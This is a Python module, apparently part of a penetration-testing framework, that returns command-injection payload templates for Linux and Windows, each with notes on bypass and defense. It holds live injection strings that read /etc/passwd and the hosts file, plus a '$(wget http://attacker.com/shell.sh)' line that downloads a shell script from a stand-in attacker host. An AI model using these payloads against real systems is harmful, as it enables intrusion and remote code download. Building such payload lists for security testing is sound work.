"""
CMDi Module - Sample Implementation
Generate Command Injection payload templates

This is a SAMPLE implementation to test the framework.
Replace with your full CMDi payload library.
"""


def run(args):
    """
    Generate command injection payloads based on arguments
    
    Args:
        args: Command-line arguments (includes os type)
        
    Returns:
        List of payload dictionaries
    """
    
    # Linux/Unix payloads
    linux_payloads = [
        {
            'payload': '; ls -la',
            'context': 'Semicolon Separator',
            'description': 'List directory contents',
            'bypass': 'Works when semicolon is not filtered',
            'defense': 'Whitelist allowed commands, avoid shell execution'
        },
        {
            'payload': '| cat /etc/passwd',
            'context': 'Pipe Separator',
            'description': 'Read password file',
            'bypass': 'Chains commands with pipe',
            'defense': 'Input validation, use safer APIs'
        },
        {
            'payload': '&& whoami',
            'context': 'AND Separator',
            'description': 'Display current user',
            'bypass': 'Executes if previous command succeeds',
            'defense': 'Avoid system() calls, sanitize input'
        },
        {
            'payload': '|| id',
            'context': 'OR Separator',
            'description': 'Display user/group IDs',
            'bypass': 'Executes if previous command fails',
            'defense': 'Use parameterized execution'
        },
        {
            'payload': '`uname -a`',
            'context': 'Backtick Substitution',
            'description': 'System information',
            'bypass': 'Command substitution technique',
            'defense': 'Escape shell metacharacters'
        },
        {
            'payload': '$(wget http://attacker.com/shell.sh)',
            'context': 'Command Substitution',
            'description': 'Download malicious file',
            'bypass': 'Alternative substitution syntax',
            'defense': 'Principle of least privilege'
        }
    ]
    
    # Windows payloads
    windows_payloads = [
        {
            'payload': '& dir',
            'context': 'Ampersand Separator',
            'description': 'List directory contents',
            'bypass': 'Works when ampersand is not filtered',
            'defense': 'Whitelist allowed commands'
        },
        {
            'payload': '| type C:\\Windows\\System32\\drivers\\etc\\hosts',
            'context': 'Pipe Separator',
            'description': 'Read hosts file',
            'bypass': 'Chains commands with pipe',
            'defense': 'Input validation'
        },
        {
            'payload': '&& whoami',
            'context': 'AND Separator',
            'description': 'Display current user',
            'bypass': 'Executes if previous command succeeds',
            'defense': 'Avoid cmd.exe, use safer APIs'
        },
        {
            'payload': '|| hostname',
            'context': 'OR Separator',
            'description': 'Display computer name',
            'bypass': 'Executes if previous command fails',
            'defense': 'Use parameterized execution'
        }
    ]
    
    # Select payloads based on OS type
    if args.os == 'linux':
        return linux_payloads
    elif args.os == 'windows':
        return windows_payloads
    elif args.os == 'unix':
        return linux_payloads  # Unix similar to Linux
    else:
        # Default to Linux
        return linux_payloads